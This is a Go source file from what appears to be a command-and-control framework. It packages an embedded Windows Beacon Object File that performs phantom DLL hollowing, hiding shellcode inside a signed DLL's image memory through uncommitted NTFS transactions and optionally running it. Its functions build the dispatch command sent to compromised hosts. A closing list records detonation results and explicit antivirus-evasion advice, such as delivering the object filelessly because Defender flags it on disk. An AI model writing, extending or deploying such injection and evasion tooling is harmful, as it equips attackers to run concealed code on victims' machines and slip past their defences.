// Package phantombof ships the prebuilt Windows Phantom DLL Hollowing BOF and
// the helper that dispatches it to a peer. The object is compiled from
// bof-src/phantom/ (see that directory's build.sh) and embedded here, so no
// object ever touches the target's disk.
//
// WHAT PROBLEM IT SOLVES. Every other way this framework puts code in memory
// lands in MEM_PRIVATE, +RX, backed by nothing — the reflective PE loader
// states that in its own rest-gaps, and it cannot be fixed by changing
// permissions, because the VAD and the section control area are immutable.
// Forrest Orr's measurement is the reason: on a normal Windows host executable
// memory is almost exclusively MEM_IMAGE, so MEM_PRIVATE +RX is a statistical
// outlier however the pages are protected. This BOF produces a +RX region of
// type MEM_IMAGE whose backing file resolves to a real, signed, unmodified DLL.
//
// THREE MODES, and the operator is expected to run the first one:
//
//	probe  Select a host DLL and an implant site. Writes nothing, maps nothing,
//	       creates no section. Its output is the only part of this technique
//	       that can be checked against the host before anything is modified.
//	map    Classic DLL hollowing. No privilege required. Leaves two artifacts
//	       that defenders query directly: a protection change on IMAGE memory
//	       after mapping, and one PRIVATE page inside a shared image mapping
//	       (copy-on-write).
//	txf    Phantom hollowing through an NTFS transaction. Leaves NEITHER of
//	       those, because the view is created from a transacted file that
//	       already contains the payload. Costs a WRITE handle to the DLL, which
//	       System32 does not grant an unprivileged user — so the operator
//	       copies a signed DLL somewhere writable first.
//
// Windows-x64 only. NtCreateSection(SEC_IMAGE), NtCreateTransaction and
// CreateFileTransactedW have no portable equivalent, so Object() returns an
// honest error on every other target rather than a silent no-op.
//
// Clean-room: the technique is Forrest Orr's ("Masking Malicious Memory
// Artifacts - Part I") and the mode split follows daem0nc0re/TangledWinExec's
// PhantomDllHollower (BSD-3-Clause). No code from either is reused.
package phantombof

import (
	"embed"
	"encoding/base64"
	"fmt"

	"internal/sync-mesh/pkg/bof"
)

//go:embed objs/phantom.coff.x64.o
var objFS embed.FS

// Modes the BOF understands. The string values are what the C reads, and only
// the first character is examined there — so these constants are the single
// place the spelling lives.
const (
	// ModeProbe selects a host DLL and an implant site and reports them.
	// Nothing is written, nothing is mapped, no section is created.
	ModeProbe = "probe"
	// ModeMap is classic DLL hollowing: SEC_IMAGE from a read handle, then
	// NtProtect the .text page to RW, write, protect back.
	ModeMap = "map"
	// ModeTxF is phantom hollowing: write into a transacted file handle, then
	// create the SEC_IMAGE section from THAT handle. The transaction is never
	// committed, so the bytes never reach disk.
	ModeTxF = "txf"
)

// Object returns the embedded BOF for the given target OS/arch.
func Object(os, arch string) ([]byte, error) {
	switch os {
	case "windows", "win":
		switch arch {
		case "", "x64", "amd64", "x86_64":
			data, err := objFS.ReadFile("objs/phantom.coff.x64.o")
			if err != nil {
				return nil, fmt.Errorf("phantombof: embedded object missing: %w", err)
			}
			return data, nil
		default:
			return nil, fmt.Errorf("phantombof: unsupported arch %q — the BOF is Windows x64 "+
				"(the site selector and the PE offsets it reads are PE32+ only)", arch)
		}
	default:
		return nil, fmt.Errorf("phantombof: unsupported OS %q — Phantom DLL Hollowing is "+
			"Windows-only (NtCreateSection(SEC_IMAGE) + NTFS transactions); there is no "+
			"equivalent on this target", os)
	}
}

// Modes returns the valid mode names, so a caller can validate without
// duplicating the list.
func Modes() []string { return []string{ModeProbe, ModeMap, ModeTxF} }

// ValidMode reports whether m is one this BOF implements.
func ValidMode(m string) bool {
	for _, v := range Modes() {
		if v == m {
			return true
		}
	}
	return false
}

// Args packs the BOF's go() arguments in the exact order the C reads them
// (mode, payload, exec). It is the single place the layout lives, so a caller
// that runs the object directly through bof.RunNamed cannot drift from
// BuildPayload.
//
// exec decides whether a thread is started at the implanted address. It is
// SEPARATE from the mode on purpose: implanting and executing are two
// decisions, and `map`/`txf` with exec=false is the way to verify the mapping
// landed before anything runs in it.
//
// hostDLL overrides the System32 search with one specific file. Empty means
// search. It is effectively REQUIRED for ModeTxF: a transacted open needs
// GENERIC_WRITE on the file, and System32 does not grant that even to an
// administrator because its files are owned by TrustedInstaller — so the
// operator copies a signed DLL somewhere writable and names it here.
func Args(mode string, payload []byte, exec bool, hostDLL string) []byte {
	e := int32(0)
	if exec {
		e = 1
	}
	// hostDLL is always packed, empty or not: BeaconDataExtract reads a
	// length-prefixed blob at the cursor either way, so an omitted argument
	// would be read from whatever follows.
	return bof.PackArgs(mode, payload, e, hostDLL)
}

// BuildPayload returns the full `bof <base64_obj> go <base64_args>` command
// string to send to a Windows rascal.
//
//	mode     ModeProbe, ModeMap or ModeTxF.
//	hostDLL  use THIS DLL instead of searching System32; "" means search.
//	payload  position-independent shellcode. Required for map/txf; for probe it
//	         may be nil, and then its LENGTH is what the selector sizes the
//	         search against — pass the real payload, or at least its true size,
//	         or a probe will approve a site the payload does not fit in.
//	exec     start a thread at the implanted address.
func BuildPayload(os, arch, mode string, payload []byte, exec bool, hostDLL string) (string, error) {
	obj, err := Object(os, arch)
	if err != nil {
		return "", err
	}
	if !ValidMode(mode) {
		return "", fmt.Errorf("phantombof: unknown mode %q (want %v)", mode, Modes())
	}
	if mode != ModeProbe && len(payload) == 0 {
		return "", fmt.Errorf("phantombof: mode %q needs a payload", mode)
	}
	if mode == ModeProbe && exec {
		return "", fmt.Errorf("phantombof: probe never executes anything, so exec=true is a " +
			"contradiction rather than a no-op")
	}
	return "bof " + base64.StdEncoding.EncodeToString(obj) + " go " +
		base64.StdEncoding.EncodeToString(Args(mode, payload, exec, hostDLL)), nil
}

// RestGaps is what this BOF does not do, returned as data so the command help,
// the wiki and the evasion builder's rest-gap surface all read the same list
// rather than three drifting copies.
func RestGaps() []string {
	return []string{
		"DETONATED, on Windows 11 ARM64 build 26200 under x64 emulation (TDC, 2026-10-13). " +
			"All three modes ran: probe selected a host; map implanted and VirtualQuery " +
			"reported Type=MEM_IMAGE (0x1000000) Protect=0x20; txf mapped a phantom section " +
			"with the payload already resident and the host DLL's on-disk SHA-256 UNCHANGED; " +
			"both modes started a thread at the implanted address. What is still unverified is " +
			"narrower and stated below: no native-x64 host, no EDR in the path, and no memory " +
			"scanner was pointed at the result.",
		"VERIFIED UNDER EMULATION, NOT NATIVELY. The run was an x64 BOF on an ARM64 host via " +
			"Prism. The NT calls are the same, but the address-space layout is not — which is " +
			"exactly what produced the one hard failure found: txf against an ARM64 host DLL " +
			"returns STATUS_CONFLICTING_ADDRESSES (0xC0000018) because the transacted section " +
			"cannot be relocated off its preferred base of 0x180000000, which the emulation " +
			"layer occupies. A native-x64 Windows host is still untested.",
		"THE HOST DLL'S MACHINE TYPE MUST MATCH THE PROCESS, and that is now enforced. On the " +
			"ARM64 test host 536 of 557 System32 DLLs were rejected for this reason — so on a " +
			"mixed-architecture host the System32 search may find nothing and the operator has " +
			"to name a host DLL explicitly.",
		"DEFENDER CATCHES THE FILE, NOT THE TECHNIQUE — measured. " +
			"VirTool:Win64/Bofprocinj.A fires on one PE carrying BOTH an in-memory COFF " +
			"loader and an embedded BOF object; the object alone and a loader with no " +
			"embedded object both survive an explicit scan. The FILELESS path (object " +
			"over the network into memory, straight to the loader) raised no detection at " +
			"all with real-time protection, behaviour monitoring and IOAV on. So: do not " +
			"bake the object into a dropper and write it to disk. Caveat: that is Defender, " +
			"NOT an EDR — no kernel telemetry or ETW-TI consumer was in the path, and no " +
			"memory scanner was pointed at the resulting mapping.",
		"THE MAPPING IS NOT IN THE PEB LOADER LISTS. An image region with no matching " +
			"LDR_DATA_TABLE_ENTRY is itself an artifact — Forrest Orr says so, and Moneta " +
			"flags exactly that. Linking the module in would fix it and is deliberately NOT " +
			"implemented: it means writing hand-built loader structures at version-dependent " +
			"offsets, and a wrong offset kills the host process. That is not something to " +
			"ship unverified.",
		"mode `map` leaves the two artifacts it was designed around: an NtProtect on image " +
			"memory after mapping, and one private (copy-on-write) page inside a shared image " +
			"mapping. Only `txf` avoids both.",
		"mode `txf` needs a WRITE handle to the host DLL. System32 does not grant one to an " +
			"unprivileged user, so the operator must copy a signed DLL into a writable " +
			"directory — which is a less convincing path to a human analyst even though the " +
			"file is still genuinely Microsoft-signed.",
		"TxF is deprecated. Microsoft has discouraged it for years and a future Windows may " +
			"remove or restrict it; when NtCreateTransaction fails, `map` is the fallback and " +
			"the BOF says so rather than falling back silently.",
		"The host DLL is the FIRST suitable one found in System32, not the best one. Walking " +
			"the whole directory to rank candidates means opening every PE in System32, which " +
			"is the loudest thing this BOF could do.",
		"No payload encryption at rest in the mapping. The implanted bytes sit in .text in " +
			"cleartext, so a memory scanner that reads the region still sees the shellcode — " +
			"this hides WHERE the code lives, not WHAT it is. Pair it with bof-src/sleepmask.",
		"x64 only. The selector reads PE32+ optional-header offsets; a 32-bit host needs the " +
			"PE32 variant it already understands but has never been built for.",
	}
}
